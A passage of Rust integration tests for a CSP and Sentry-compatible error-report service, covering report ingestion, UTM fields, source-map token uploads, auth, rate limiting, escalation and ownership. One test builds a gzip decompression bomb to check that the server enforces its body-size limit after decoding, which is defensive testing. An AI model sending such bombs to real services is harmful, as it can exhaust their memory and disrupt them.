        .unwrap();
        let by_type: Vec<(&str, i64)> = by_type.iter().map(|(t, n)| (t.as_str(), *n)).collect();
        assert_eq!(
            by_type,
            [
                ("coep", 1),
                ("coop", 1),
                ("csp", 1),
                ("integrity", 2),
                ("permissions-policy", 1)
            ]
        );
        assert_eq!(
            scalar(&db, "SELECT count(*) FROM reports WHERE project_id = $1 AND report_type = 'integrity' AND issue_id IS NOT NULL", project).await,
            2
        );
        assert_eq!(
            scalar(
                &db,
                "SELECT count(*) FROM reports WHERE project_id = $1 AND raw::text LIKE '%s3cret%'",
                project
            )
            .await,
            0
        );

        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let c = login(addr, &viewer, &pw).await.cookie();
        let issues = api(
            addr,
            "POST",
            "/api/issues",
            &c,
            json!({ "project": project, "report_type": "integrity" }),
        )
        .await
        .json();
        let titles: Vec<&str> = issues["items"]
            .as_array()
            .unwrap()
            .iter()
            .map(|i| i["title"].as_str().unwrap())
            .collect();
        assert_eq!(titles.len(), 2, "{issues}");
        assert!(
            titles.contains(&"script without integrity: cdn.example.net"),
            "{titles:?}"
        );

        let now = chrono::Utc::now();
        let scope = |filter: Value| json!({ "project": project, "from": now - chrono::TimeDelta::hours(1), "to": now + chrono::TimeDelta::minutes(1), "filter": filter });
        let only = json!({ "and": [{ "field": "report_type", "op": "eq", "value": "integrity" }] });
        let reports = api(addr, "POST", "/api/reports", &c, scope(only))
            .await
            .json();
        let items = reports["items"].as_array().unwrap();
        assert_eq!(items.len(), 2, "{reports}");
        assert!(items.iter().all(|r| r["report_type"] == "integrity"));
        let detail = api(
            addr,
            "GET",
            &format!("/api/reports/{}", items[0]["id"]),
            &c,
            Value::Null,
        )
        .await
        .json();
        assert_eq!(detail["report_type"], "integrity");
        let facets = api(
            addr,
            "POST",
            "/api/facets/report_type",
            &c,
            scope(json!({ "and": [] })),
        )
        .await
        .json();
        assert!(
            facets
                .as_array()
                .unwrap()
                .iter()
                .any(|f| f["value"] == "integrity" && f["count"] == 2),
            "{facets}"
        );
        let fields = api(addr, "GET", "/api/fields", &c, Value::Null)
            .await
            .json();
        assert!(
            fields
                .as_array()
                .unwrap()
                .iter()
                .any(|f| f["name"] == "report_type"
                    && f["issue_only"] == false
                    && f["pick"] == true),
            "{fields}"
        );

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    /// #2: UTM values of the page URL are stored and queryable, the stored URL has no query.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn utm_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let body = String::from_utf8(
            include_bytes!("../tests/fixtures/chrome-legacy-host.json").to_vec(),
        )
        .unwrap()
        .replace(
            "?step=2&",
            "?utm_source=news&utm_medium=email&utm_campaign=Winter%20Sale&utm_term=csp&step=2&",
        );
        let r = send(addr, "POST", &format!("/r/{key}"), &[], body.as_bytes()).await;
        assert_eq!(r.status, 204, "{}", r.body);
        assert_eq!(
            wait_for(
                &db,
                "SELECT count(*) FROM reports WHERE project_id = $1",
                project,
                1
            )
            .await,
            1
        );
        let (path, raw, src, medium, campaign, term): (String, String, String, String, String, Option<String>) =
            sqlx::query_as(
                "SELECT document_path, raw::text, utm_source, utm_medium, utm_campaign, tags->>'utm_term'
                 FROM reports WHERE project_id = $1",
            )
            .bind(project)
            .fetch_one(&db)
            .await
            .unwrap();
        assert_eq!(path, "/checkout");
        assert!(!raw.contains("utm_") && !raw.contains("s3cret"), "{raw}");
        assert_eq!(
            (
                src.as_str(),
                medium.as_str(),
                campaign.as_str(),
                term.as_deref()
            ),
            ("news", "email", "Winter Sale", Some("csp"))
        );
        assert_eq!(
            scalar(&db, "SELECT count(*) FROM dim_values WHERE project_id = $1 AND field = 'utm_campaign' AND value = 'Winter Sale'", project).await,
            1
        );

        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let c = login(addr, &viewer, &pw).await.cookie();
        let now = chrono::Utc::now();
        let scope = json!({ "project": project, "from": now - chrono::TimeDelta::hours(1), "to": now + chrono::TimeDelta::minutes(1),
            "filter": { "and": [{ "field": "utm_campaign", "op": "eq", "value": "Winter Sale" }] } });
        let reports = api(addr, "POST", "/api/reports", &c, scope.clone())
            .await
            .json();
        let items = reports["items"].as_array().unwrap();
        assert_eq!(items.len(), 1, "{reports}");
        let detail = api(
            addr,
            "GET",
            &format!("/api/reports/{}", items[0]["id"]),
            &c,
            Value::Null,
        )
        .await
        .json();
        assert_eq!(
            (
                &detail["utm_source"],
                &detail["utm_medium"],
                &detail["utm_campaign"]
            ),
            (&json!("news"), &json!("email"), &json!("Winter Sale"))
        );
        let mut top = scope;
        top["field"] = json!("utm_campaign");
        let mut term = top.clone();
        let top = api(addr, "POST", "/api/query/topn", &c, top).await.json();
        assert_eq!(top[0]["value"], "Winter Sale", "{top}");
        term["field"] = json!("tag.utm_term");
        let term = api(addr, "POST", "/api/query/topn", &c, term).await;
        assert_eq!(term.status, 200, "{}", term.body);
        assert_eq!(term.json()[0]["value"], "csp", "{}", term.body);
        let all = json!({ "project": project, "from": now - chrono::TimeDelta::hours(1), "to": now + chrono::TimeDelta::minutes(1) });
        let camp = api(addr, "POST", "/api/query/campaigns", &c, all)
            .await
            .json();
        assert_eq!(camp["current"]["reports"], 1, "{camp}");
        assert_eq!(camp["current"]["campaign_reports"], 1, "{camp}");
        assert_eq!(camp["current"]["campaigns"], 1, "{camp}");
        assert_eq!(camp["current"]["enforce"], 1, "{camp}");
        assert_eq!(camp["current"]["blocked_hosts"], 1, "{camp}");
        assert_eq!(camp["previous"]["campaign_reports"], 0, "{camp}");
        let row = &camp["rows"][0];
        assert_eq!(
            (
                &row["campaign"],
                &row["source"],
                &row["medium"],
                &row["reports"]
            ),
            (
                &json!("Winter Sale"),
                &json!("news"),
                &json!("email"),
                &json!(1)
            )
        );

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    fn gzip(data: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        e.write_all(data).unwrap();
        e.finish().unwrap()
    }

    /// Source maps (#18): a token uploads a bundle the way sentry-cli does (options → chunks →
    /// assemble), the captured `scripts/sentry-demo` event comes back with original frames.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn source_map_upload_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (other, _) = new_project(&db).await;
        let slug: String = sqlx::query_scalar("SELECT slug FROM projects WHERE id = $1")
            .bind(project)
            .fetch_one(&db)
            .await
            .unwrap();
        let other_slug: String = sqlx::query_scalar("SELECT slug FROM projects WHERE id = $1")
            .bind(other)
            .fetch_one(&db)
            .await
            .unwrap();
        let addr = spawn(state(db.clone(), valkey).0).await;
        let (viewer, vpw) = new_user(&db, "viewer", false).await;
        let viewer_c = login(addr, &viewer, &vpw).await.cookie();
        let (analyst, apw) = new_user(&db, "analyst", false).await;
        let analyst_c = login(addr, &analyst, &apw).await.cookie();

        // --- token management: analysts and admins; the token is shown once
        let new = json!({ "name": "ci", "projects": [project] });
        let r = api(addr, "POST", "/api/tokens", &viewer_c, new.clone()).await;
        assert_eq!(r.status, 403);
        let r = api(
            addr,
            "POST",
            "/api/tokens",
            &analyst_c,
            json!({ "name": "x", "projects": [] }),
        )
        .await;
        assert_eq!(r.status, 400);
        let r = api(addr, "POST", "/api/tokens", &analyst_c, new).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let (token_id, token) = (
            r.json()["id"].as_i64().unwrap(),
            r.json()["token"].as_str().unwrap().to_owned(),
        );
        assert!(token.starts_with("sntryu_"));
        let list = api(addr, "GET", "/api/tokens", &analyst_c, Value::Null).await;
        assert!(
            !list.body.contains(&token),
            "the list never shows the token"
        );
        let row = list
            .json()
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["id"] == token_id)
            .cloned()
            .unwrap();
        assert_eq!(row["projects"], json!([project]));
        assert_eq!(row["scopes"], json!(["uploads:write"]));
        let bearer = format!("Bearer {token}");
        let auth = [("Authorization", bearer.as_str())];

        // --- a token is no session, a session is no token
        assert_eq!(
            send(addr, "GET", "/api/auth/me", &auth, b"").await.status,
            401
        );
        assert_eq!(
            send(addr, "GET", "/api/tokens", &auth, b"").await.status,
            401
        );
        let options = "/api/0/organizations/acme/chunk-upload/";
        let r = send(addr, "GET", options, &[("Cookie", analyst_c.as_str())], b"").await;
        assert_eq!(r.status, 401);
        let r = send(
            addr,
            "GET",
            options,
            &[("Authorization", "Bearer sntryu_0000")],
            b"",
        )
        .await;
        assert_eq!(r.status, 401);

        let r = send(addr, "GET", options, &auth, b"").await;
        assert_eq!(r.status, 200, "{}", r.body);
        let opts = r.json();
        assert_eq!(opts["hashAlgorithm"], "sha1");
        let upload = opts["url"].as_str().unwrap().to_owned();
        assert!(
            upload.starts_with("/api/0/"),
            "relative: sentry-cli resolves it against its URL"
        );

        // --- the bundle of the demo's app chunk, in two chunks
        let debug_id = "69559198-bd64-4803-82fb-c3e3a3767e03";
        let headers = json!({ "debug-id": debug_id });
        let zip = sentry::upload::tests::bundle(&[
            (
                "_/_/index.js",
                json!({ "type": "minified_source", "headers": headers }),
                include_bytes!("../tests/fixtures/sentry-demo/index-762NNmpL.js"),
            ),
            (
                "_/_/index.js.map",
                json!({ "type": "source_map", "headers": headers }),
                include_bytes!("../tests/fixtures/sentry-demo/index-762NNmpL.js.map"),
            ),
        ]);
        let sha1 = |b: &[u8]| {
            use sha1::Digest;
            ingest::hex(&sha1::Sha1::digest(b))
        };
        let (a, b) = zip.split_at(zip.len() / 2);
        let chunks = [sha1(a), sha1(b)];
        let assemble = "/api/0/organizations/acme/artifactbundle/assemble/";
        let req = |projects: &[&str]| {
            json!({ "checksum": sha1(&zip), "chunks": chunks, "projects": projects }).to_string()
        };
        let r = send(addr, "POST", assemble, &auth, req(&[&slug]).as_bytes()).await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert_eq!(r.json()["state"], "not_found");
        assert_eq!(r.json()["missingChunks"], json!(chunks));
        let r = send(
            addr,
            "POST",
            assemble,
            &auth,
            req(&[&other_slug]).as_bytes(),
        )
        .await;
        assert_eq!(r.status, 403, "no access to another project");

        let multipart = |parts: &[(&str, &str, &[u8])]| {
            let mut body = Vec::new();
            for (field, name, data) in parts {
                body.extend_from_slice(format!("--B\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{name}\"\r\nContent-Type: application/octet-stream\r\n\r\n").as_bytes());
                body.extend_from_slice(data);
                body.extend_from_slice(b"\r\n");
            }
            body.extend_from_slice(b"--B--\r\n");
            body
        };
        let form = [auth[0], ("Content-Type", "multipart/form-data; boundary=B")];
        let r = send(
            addr,
            "POST",
            &upload,
            &form,
            &multipart(&[("file", &chunks[1], a)]),
        )
        .await;
        assert_eq!(r.status, 400, "a chunk must match its name");
        let gz = gzip(b);
        let body = multipart(&[("file", &chunks[0], a), ("file_gzip", &chunks[1], &gz)]);
        let r = send(addr, "POST", &upload, &form, &body).await;
        assert_eq!(r.status, 200, "{}", r.body);
        for _ in 0..2 {
            // The CLI polls once more after `ok`: still `ok`, though the chunks are gone.
            let r = send(
                addr,
                "POST",
                assemble,
                &auth,
                req(&[&project.to_string()]).as_bytes(),
            )
            .await;
            assert_eq!(
                (r.status, r.json()["state"].as_str()),
                (200, Some("ok")),
                "{}",
                r.body
            );
        }
        let stored: i64 = sqlx::query_scalar(
            "SELECT count(*) FROM artifacts WHERE project_id = $1 AND debug_id = $2",
        )
        .bind(project)
        .bind(debug_id)
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(stored, 2);

        // --- the captured browser event: frames of the app chunk are symbolicated
        let path = format!("/api/{project}/envelope/?sentry_key={key}");
        let event: &[u8] = include_bytes!("../tests/fixtures/sentry-demo/event.envelope");
        let r = send(
            addr,
            "POST",
            &path,
            &[("Content-Type", "text/plain;charset=UTF-8")],
            event,
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let n = wait_for(
            &db,
            "SELECT count(*) FROM events WHERE project_id = $1",
            project,
            1,
        )
        .await;
        assert_eq!(n, 1);
        let (culprit, frame): (String, Value) = sqlx::query_as(
            "SELECT i.culprit, e.data->'exception'->'values'->0->'stacktrace'->'frames'->3
             FROM events e JOIN issues i ON i.id = e.issue_id WHERE e.project_id = $1",
        )
        .bind(project)
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(culprit, "src/cart.js in totalPrice");
        assert_eq!(frame["lineno"], 7);
        assert!(
            frame["context_line"]
                .as_str()
                .unwrap()
                .contains("throw new TypeError")
        );

        // --- revoked: nothing more
        let r = api(
            addr,
            "DELETE",
            &format!("/api/tokens/{token_id}"),
            &viewer_c,
            Value::Null,
        )
        .await;
        assert_eq!(r.status, 403);
        let r = api(
            addr,
            "DELETE",
            &format!("/api/tokens/{token_id}"),
            &analyst_c,
            Value::Null,
        )
        .await;
        assert_eq!(r.status, 204);
        assert_eq!(send(addr, "GET", options, &auth, b"").await.status, 401);
        let actions: Vec<String> = sqlx::query_scalar(
            "SELECT action FROM audit_log WHERE target = $1 AND action LIKE 'token.%' ORDER BY id",
        )
        .bind(token_id.to_string())
        .fetch_all(&db)
        .await
        .unwrap();
        assert_eq!(actions, ["token.create", "token.revoke"]);
    }

    /// Sentry SDK endpoints (#17): real browser SDK envelopes, compression, auth, rate limits,
    /// and CSP reports via `/security/` ending up as issues.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn sentry_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey.clone(),
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let auth = format!(
            "sentry_version=7&sentry_key={key}&sentry_client=sentry.javascript.browser%2F11.27.0"
        );
        let path = format!("/api/{project}/envelope/?{auth}");
        let event: &[u8] = include_bytes!("../tests/fixtures/sentry-browser-event.envelope");
        // What the browser SDK sends (captured): text/plain, auth in the query, from another origin.
        let browser = [
            ("Content-Type", "text/plain;charset=UTF-8"),
            ("Origin", "https://shop.example.com"),
        ];
        let id = "1808dddabd284e4caa58090f4b5edcb0";
        let with = |extra: (&'static str, &'static str)| [browser[0], browser[1], extra];

        let r = send(addr, "POST", &path, &browser, event).await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert_eq!(r.json()["id"], id);
        let head = r.head.to_ascii_lowercase();
        assert!(head.contains("access-control-allow-origin: *"), "{head}");
        assert!(
            head.contains("access-control-expose-headers") && head.contains("x-sentry-rate-limits"),
            "{head}"
        );
        for fixture in [
            &include_bytes!("../tests/fixtures/sentry-browser-session.envelope")[..],
            include_bytes!("../tests/fixtures/sentry-browser-client-report.envelope"),
        ] {
            assert_eq!(
                send(addr, "POST", &path, &browser, fixture).await.status,
                200
            );
        }

        // Compression: gzip is decoded, `UTF-8` is ignored, a zip bomb hits the limit after decoding.
        let r = send(
            addr,
            "POST",
            &path,
            &with(("Content-Encoding", "gzip")),
            &gzip(event),
        )
        .await;
        assert_eq!(
            (r.status, r.json()["id"].as_str()),
            (200, Some(id)),
            "{}",
            r.body
        );
        let r = send(
            addr,
            "POST",
            &path,
            &with(("Content-Encoding", "UTF-8")),
            event,
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let bomb = gzip(&vec![b'\n'; sentry::BODY_LIMIT * 2]);
        assert!(bomb.len() < 100_000);
        let r = send(
            addr,
            "POST",
            &path,
            &with(("Content-Encoding", "gzip")),
            &bomb,
        )
        .await;
        assert_eq!(r.status, 413);

        // CORS preflight for SDKs that send auth or encoding headers.
        let pre = send(
            addr,
            "OPTIONS",
            &path,
            &[
                ("Origin", "https://shop.example.com"),
                ("Access-Control-Request-Method", "POST"),
                (
                    "Access-Control-Request-Headers",
                    "x-sentry-auth,content-encoding",
                ),
            ],
            b"",
        )
        .await;
        let head = pre.head.to_ascii_lowercase();
        assert!(
            pre.status == 200 && head.contains("x-sentry-auth"),
            "{head}"
        );

        // Auth: wrong project, two sources, unknown key, none; tunnel via the envelope `dsn`.
        let xsa = format!("Sentry sentry_version=7, sentry_key={key}");
        let other = format!("/api/{}/envelope/?{auth}", project + 1_000_000);
        let r = send(addr, "POST", &other, &browser, event).await;
        assert_eq!(r.status, 403);
        assert!(
            r.head
                .to_ascii_lowercase()
                .contains("x-sentry-error: project id does not match")
        );
        let r = send(
            addr,
            "POST",
            &path,
            &[browser[0], ("X-Sentry-Auth", &xsa)],
            event,
        )
        .await;
        assert_eq!(r.status, 400);
        assert!(
            r.head
                .to_ascii_lowercase()
                .contains("x-sentry-error: multiple authorization payloads")
        );
        let unknown =
            format!("/api/{project}/envelope/?sentry_key=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");
        assert_eq!(
            send(addr, "POST", &unknown, &browser, event).await.status,
            403
        );
        let bare = format!("/api/{project}/envelope/");
        assert_eq!(send(addr, "POST", &bare, &browser, event).await.status, 400);
        let tunneled = format!(
            "{{\"dsn\":\"https://{key}@scout.test/{project}\"}}\n{{\"type\":\"event\"}}\n{{}}\n"
        );
        let r = send(addr, "POST", &bare, &browser, tunneled.as_bytes()).await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert_eq!(
            send(addr, "POST", &path, &browser, b"not an envelope")
                .await
                .status,
            400
        );

        // Deprecated /store/ with the X-Sentry-Auth header.
        let store = format!("/api/{project}/store/");
        let body = format!("{{\"event_id\":\"{id}\",\"message\":\"hi\"}}");
        let r = send(
            addr,
            "POST",
            &store,
            &[("X-Sentry-Auth", &xsa)],
            body.as_bytes(),
        )
        .await;
        assert_eq!(
            (r.status, r.json()["id"].as_str()),
            (200, Some(id)),
            "{}",
            r.body
        );

        // The API next to the Sentry routes still answers as the API (no session: 401).
        assert_eq!(
            send(addr, "GET", "/api/projects", &[], b"").await.status,
            401
        );

        // CSP to Sentry's security endpoint: same pipeline as /r/, environment from the query.
        let sec = format!(
            "/api/{project}/security/?sentry_key={key}&sentry_environment=prod&sentry_release=2.0"
        );
        let r = send(
            addr,
            "POST",
            &sec,
            &[("Content-Type", "application/csp-report")],
            include_bytes!("../tests/fixtures/chrome-legacy-host.json"),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let sql = "SELECT count(*) FROM reports WHERE project_id = $1 AND env = 'prod' AND release = '2.0' AND tags = '{}'::jsonb";
        assert_eq!(wait_for(&db, sql, project, 1).await, 1);
        let issues = "SELECT count(*) FROM issues WHERE project_id = $1 AND blocked_host = 'evil.example.net'";
        assert_eq!(wait_for(&db, issues, project, 1).await, 1);

        // Error events (#18): the fixture three times (plain, gzip, `UTF-8`), the tunneled `{}`
        // and the /store/ message become issues and events.
        let events = "SELECT count(*) FROM events WHERE project_id = $1";
        assert_eq!(wait_for(&db, events, project, 5).await, 5);
        let fixture = "SELECT report_count FROM issues WHERE project_id = $1 AND report_type = 'error'
            AND title = 'Error: fixture error' AND level = 'error' AND priority = 'high'
            AND grouping_version = 1 AND last_release = 'fixture@1.0.0' AND platform = 'javascript'";
        assert_eq!(wait_for(&db, fixture, project, 3).await, 3);
        let others = "SELECT count(*) FROM issues WHERE project_id = $1 AND report_type = 'error'
            AND title IN ('<unlabeled event>', 'hi')";
        assert_eq!(wait_for(&db, others, project, 2).await, 2);
        let release =
            "SELECT count(*) FROM releases WHERE project_id = $1 AND version = 'fixture@1.0.0'";
        assert_eq!(wait_for(&db, release, project, 1).await, 1);
        let stored = "SELECT count(*) FROM events WHERE project_id = $1 AND browser = 'Chrome'
            AND environment = 'test' AND data->'exception'->'values'->0->>'value' = 'fixture error'
            AND data->'request'->'headers' IS NULL";
        assert_eq!(wait_for(&db, stored, project, 3).await, 3);

        // client_report outcomes and item categories in /metrics.
        let m = send(addr, "GET", "/metrics", &[], b"").await.body;
        assert!(
            m.contains("cspscout_sentry_client_discarded_total{reason=\"before_send\",category=\"error\"} 2"),
            "{m}"
        );
        assert!(
            m.contains("cspscout_sentry_items_total{category=\"session\"}"),
            "{m}"
        );
        assert!(m.contains("cspscout_sentry_events_written_total 5"), "{m}");

        // Flood: the key's error window is full (this and the next minute, so no boundary race).
        let minute = chrono::Utc::now().timestamp() / 60;
        let mut conn = valkey.clone();
        for m in [minute, minute + 1] {
            let k = format!("rl:s:{key}:error:{m}");
            let _: () = redis::pipe()
                .set(&k, 1_000_000)
                .expire(&k, 120)
                .ignore()
                .query_async(&mut conn)
                .await
                .unwrap();
        }
        let r = send(addr, "POST", &path, &browser, event).await;
        assert_eq!(r.status, 429, "{}", r.body);
        let header = |name: &str| {
            r.head
                .lines()
                .find_map(|l| {
                    let (k, v) = l.split_once(':')?;
                    k.eq_ignore_ascii_case(name).then(|| v.trim().to_owned())
                })
                .unwrap_or_default()
        };
        let retry: u64 = header("retry-after")
            .parse()
            .expect("Retry-After in seconds");
        assert!((1..=60).contains(&retry));
        assert_eq!(header("x-sentry-rate-limits"), format!("{retry}:error:key"));
        // Other categories of the same key are not limited.
        let session = include_bytes!("../tests/fixtures/sentry-browser-session.envelope");
        assert_eq!(
            send(addr, "POST", &path, &browser, session).await.status,
            200
        );

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    fn error_envelope(ty: &str, value: &str, function: &str, release: &str) -> Vec<u8> {
        let event = json!({
            "level": "error", "platform": "javascript", "release": release,
            "user": { "id": "u-1", "email": "anna@example.com" },
            "exception": { "values": [{ "type": ty, "value": value, "stacktrace": { "frames": [
                { "filename": "app/cart.js", "function": function, "lineno": 3, "in_app": true }
            ] } }] }
        });
        format!("{{}}\n{{\"type\":\"event\"}}\n{event}\n").into_bytes()
    }

    /// Escalation (ADR 0031): archived issues come back, open ones are marked, once per 24 h.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn issue_escalation_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, _) = new_project(&db).await;
        let addr = spawn(state(db.clone(), valkey).0).await;
        let (name, pw) = new_user(&db, "admin", false).await;
        let cookie = login(addr, &name, &pw).await.cookie();
        let now = chrono::Utc::now();
        // Nothing listens on the integration's port.
        sqlx::query(
            "WITH i AS (INSERT INTO integrations (name, kind, config, project_ids)
                        VALUES ('escalation-' || $1, 'webhook', '{\"url\":\"http://127.0.0.1:9/\"}', ARRAY[$1]) RETURNING id),
                  r AS (INSERT INTO alert_rules (project_id, name, trigger)
                        VALUES ($1, 'escalation', 'issue.escalating') RETURNING id)
             INSERT INTO alert_rule_targets (rule_id, integration_id) SELECT r.id, i.id FROM r, i",
        )
        .bind(project)
        .execute(&db)
        .await
        .unwrap();
        // An issue first seen `days` ago; reports or events `minutes` ago.
        let issue = async |report_type: &str, days: i32| -> i64 {
            sqlx::query_scalar(
                "INSERT INTO issues (project_id, fingerprint, report_type, first_seen, last_seen)
                 VALUES ($1, $2, $3, $4 - make_interval(days => $5), $4) RETURNING id",
            )
            .bind(project)
            .bind(ingest::random_token(16).into_bytes())
            .bind(report_type)
            .bind(now)
            .bind(days)
            .fetch_one(&db)
            .await
            .unwrap()
        };
        let seen = async |issue: i64, n: i32, minutes: i32| {
            sqlx::query(
                "WITH t AS (SELECT $4 - make_interval(mins => $5) AS at, g FROM generate_series(1, $3) g),
                      r AS (INSERT INTO reports (project_id, issue_id, received_at, format, disposition, directive, blocked_kind, raw)
                            SELECT $1, $2, at, 'csp-report', 'enforce', 'img-src', 'host', '{}' FROM t
                            WHERE (SELECT report_type FROM issues WHERE id = $2) = 'csp')
                 INSERT INTO events (project_id, issue_id, event_id, received_at, occurred_at, level, data)
                 SELECT $1, $2, g::text, at, at, 'error', '{}' FROM t
                 WHERE (SELECT report_type FROM issues WHERE id = $2) <> 'csp'",
            )
            .bind(project)
            .bind(issue)
            .bind(n)
            .bind(now)
            .bind(minutes)
            .execute(&db)
            .await
            .unwrap();
        };
        let patch =
            async |path: String, body: Value| api(addr, "PATCH", &path, &cookie, body).await.status;
        let get = async |id: i64| {
            let path = format!("/api/issues/{id}");
            api(addr, "GET", &path, &cookie, Value::Null).await.json()["issue"].clone()
        };
        let archive = json!({ "status": "archived", "archive_until_escalating": true });

        let noisy = issue("csp", 30).await; // 20 in its busiest hour: at most 40
        seen(noisy, 20, 24 * 60).await;
        seen(noisy, 40, 5).await;
        assert_eq!(
            patch(format!("/api/issues/{noisy}"), archive.clone()).await,
            204
        );
        let error = issue("error", 30).await; // no history: at most 10
        seen(error, 11, 50).await;
        assert_eq!(
            patch(
                format!("/api/issues/{error}"),
                json!({ "status": "investigating" })
            )
            .await,
            204
        );
        let manual = issue("csp", 2).await;
        seen(manual, 11, 5).await;
        assert_eq!(
            patch(
                format!("/api/issues/{manual}"),
                json!({ "priority": "low" })
            )
            .await,
            204
        );
        // None of these may escalate.
        let quiet = [
            (issue("csp", 0).await, None), // younger than a day
            (
                issue("csp", 30).await,
                Some(json!({ "status": "archived" })),
            ),
            (
                issue("csp", 30).await,
                Some(json!({ "status": "resolved" })),
            ),
            (issue("feedback", 30).await, None),
        ];
        for (id, body) in &quiet {
            seen(*id, 50, 5).await;
            if let Some(b) = body {
                assert_eq!(patch(format!("/api/issues/{id}"), b.clone()).await, 204);
            }
        }

        escalation::check(&db, project, now).await.unwrap();
        assert_eq!(
            get(noisy).await["status"],
            "archived",
            "40 is still expected"
        );
        let e = get(error).await;
        assert_eq!(
            e["status"], "investigating",
            "open issues keep their status"
        );
        assert_eq!(
            (&e["escalated_count"], &e["escalated_limit"]),
            (&json!(11), &json!(10))
        );
        assert_eq!(e["priority"], "high");
        let m = get(manual).await;
        assert_eq!(m["escalated_count"], 11);
        assert_eq!(m["priority"], "low", "set by hand");
        for (id, _) in &quiet {
            assert_eq!(get(*id).await["escalated_at"], Value::Null, "issue {id}");
        }

        seen(noisy, 1, 5).await;
        escalation::check(&db, project, now).await.unwrap();
        let n = get(noisy).await;
        assert_eq!(n["status"], "escalating");
        assert_eq!(n["archived_until_escalating"], false);
        assert_eq!(
            (&n["escalated_count"], &n["escalated_limit"]),
            (&json!(41), &json!(40))
        );

        // A status set by a person ends the mark; the issue stays quiet for 24 hours.
        assert_eq!(patch(format!("/api/issues/{noisy}"), archive).await, 204);
        escalation::check(&db, project, now).await.unwrap();
        let n = get(noisy).await;
        assert_eq!(
            (&n["status"], &n["escalated_count"]),
            (&json!("archived"), &Value::Null)
        );
        assert_eq!(
            patch(
                format!("/api/issues/{noisy}"),
                json!({ "status": "escalating" })
            )
            .await,
            400
        );
        // Other tests run the global dispatcher, which moves events to deliveries: count both.
        let alerts = "SELECT (SELECT count(*) FROM alert_events WHERE project_id = $1 AND kind = 'issue.escalating')
            + (SELECT coalesce(sum((d.message->>'total')::bigint), 0)::bigint FROM alert_deliveries d
               JOIN alert_rules r ON r.id = d.rule_id WHERE r.project_id = $1)";
        assert_eq!(scalar(&db, alerts, project).await, 3, "one per escalation");

        // The interval is a project setting with fixed choices.
        let path = format!("/api/projects/{project}");
        let p = api(addr, "GET", &path, &cookie, Value::Null).await.json();
        assert_eq!(p["escalation_interval_minutes"], 15);
        assert_eq!(
            patch(path.clone(), json!({ "escalation_interval_minutes": 2 })).await,
            400
        );
        assert_eq!(
            patch(path.clone(), json!({ "escalation_interval_minutes": 5 })).await,
            204
        );
        let p = api(addr, "GET", &path, &cookie, Value::Null).await.json();
        assert_eq!(p["escalation_interval_minutes"], 5);
    }

    /// Runs the dispatcher until the project has no queued events. Another test's dispatcher may
    /// hold the lock or do the work.
    async fn dispatch_all(db: &PgPool, cfg: &alerts::Config, project: i64) {
        let queued = "SELECT count(*) FROM alert_events WHERE project_id = $1";
        for _ in 0..100 {
            alerts::dispatch::run_once(db, cfg, chrono::Utc::now())
                .await
                .unwrap();
            if scalar(db, queued, project).await == 0 {
                return;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        panic!("events of project {project} still queued");
    }

    /// Ownership (ADR 0032): the dispatcher assigns new, regressed and escalating issues that have
    /// no assignee, from their latest event or reports.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn ownership_rules_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, _) = new_project(&db).await;
        let st = state(db.clone(), valkey).0;
        let cfg = st.alerts.clone();
        let addr = spawn(st).await;
        let (anna, pw) = new_user(&db, "analyst", false).await;
        let cookie = login(addr, &anna, &pw).await.cookie();
        let (viewer, vpw) = new_user(&db, "viewer", false).await;
        let viewer_c = login(addr, &viewer, &vpw).await.cookie();
        let user = async |name: &str| -> i64 {
            sqlx::query_scalar("SELECT id FROM users WHERE username = $1")
                .bind(name)
                .fetch_one(&db)
                .await
                .unwrap()
        };
        let (anna_id, viewer_id) = (user(&anna).await, user(&viewer).await);
        let path = format!("/api/projects/{project}/ownership");
        let put = async |cookie: &str, body: Value| api(addr, "PUT", &path, cookie, body).await;

        // --- saving: roles, unknown users, names of the CODEOWNERS file
        let empty = json!({ "rules": "", "codeowners": "", "owners": {} });
        assert_eq!(put(&viewer_c, empty.clone()).await.status, 403);
        let bad = json!({ "rules": "path:* nobody-here", "codeowners": "", "owners": {} });
        assert_eq!(put(&cookie, bad).await.status, 400);
        let bad = json!({ "rules": "", "codeowners": "* @a", "owners": { "@a": 0 } });
        assert_eq!(put(&cookie, bad).await.status, 400);
